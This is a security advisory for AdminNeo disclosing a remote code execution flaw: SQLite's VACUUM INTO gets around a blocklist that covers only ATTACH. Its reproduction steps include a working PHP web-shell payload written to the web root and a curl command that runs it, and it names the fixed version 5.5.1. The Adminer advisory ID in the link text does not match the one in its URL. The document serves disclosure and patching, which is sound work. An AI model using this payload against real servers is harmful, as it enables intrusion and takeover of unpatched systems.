---
id: "ghsa-q5mp-gfjf-cf2j"
title: "GHSA-q5mp-gfjf-cf2j: AdminNeo: RCE via SQLite VACUUM INTO (ATTACH Blocklist Bypass)"
aliases:
  - "GHSA-q5mp-gfjf-cf2j"
  - "CVE-2026-96630"
order: 79738969
ghsa:
  id: "GHSA-q5mp-gfjf-cf2j"
  severity: "HIGH"
  published: "2026-10-30T22:51:37Z"
  modified: "2026-10-30T22:51:37Z"
  ecosystems:
    - "Packagist"
  packages:
    - "adminneo-org/adminneo"
  cwes:
    - "CWE-184"
---

# GHSA-q5mp-gfjf-cf2j: AdminNeo: RCE via SQLite VACUUM INTO (ATTACH Blocklist Bypass)

| Field | Value |
| --- | --- |
| Advisory | GHSA-q5mp-gfjf-cf2j |
| Aliases | CVE-2026-96630 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |
| Weaknesses | [CWE-184](https://cwe.mitre.org/data/definitions/184.html) |
| Published | 2026-10-30T22:51:37Z |
| Modified | 2026-10-30T22:51:37Z |
| Reviewed by GitHub | 2026-10-30T22:51:37Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | adminneo-org/adminneo | introduced 0, fixed 5.5.1 |  |

## Details

#### Summary
Adminer blocks `ATTACH` queries for SQLite to prevent arbitrary file creation. However, `VACUUM INTO` is not blocked and achieves the same result: writing a database file containing attacker-controlled PHP code to any path with any extension. An authenticated SQLite user can write a web shell to the web root and execute commands.

Originally reported in Adminer: [GHSA-q4f2-39gr-45jh](https://github.com/vrana/adminer/security/advisories/GHSA-gmx3-g29w-77wf)

#### Root Cause
sql.inc.php, line 146:

```php
if (DIALECT == "sqlite" && preg_match("~^$space*+ATTACH\\b~i", $q, $match)) {
    // blocked
}
```

Only `ATTACH` is in the blocklist. `VACUUM INTO` (available since SQLite 3.27.0) writes the entire database to a new file at an arbitrary path with an arbitrary extension. It is not checked.

#### Steps To Reproduce

##### 1.  Login to SQLite
1. Open AdminNeo and select driver: **SQLite**
2. Login and create a new database (e.g., `stage.db`)

##### 2. Inject PHP code and write the shell

Navigate to **SQL command** and execute:

```sql
CREATE TABLE "<?php system($_GET['c']); ?>" (i int);
VACUUM INTO '/var/www/html/shell.php';
```

The SQLite file is written to `/var/www/html/shell.php`. The table name containing `<?php` appears as raw bytes in the file. PHP's parser finds and executes it.

##### 3. Execute commands

```shell
curl "http://TARGET/shell.php?c=id"
# uid=0(root) gid=0(root) groups=0(root)
```

#### Collaborator Request

This vulnerability was discovered jointly with Yashar Shahinzadeh (GitHub: @voorivex). Could you please add him as a collaborator on this advisory and credit him as a co-discoverer? Thank you!

## References

- WEB: <https://github.com/adminneo-org/adminneo/security/advisories/GHSA-q5mp-gfjf-cf2j>
- WEB: <https://github.com/adminneo-org/adminneo/commit/cf45efb3ac34e5e7b699cdc996f6eec2814ccda1>
- PACKAGE: <https://github.com/adminneo-org/adminneo>
- WEB: <https://github.com/adminneo-org/adminneo/releases/tag/v5.5.1>
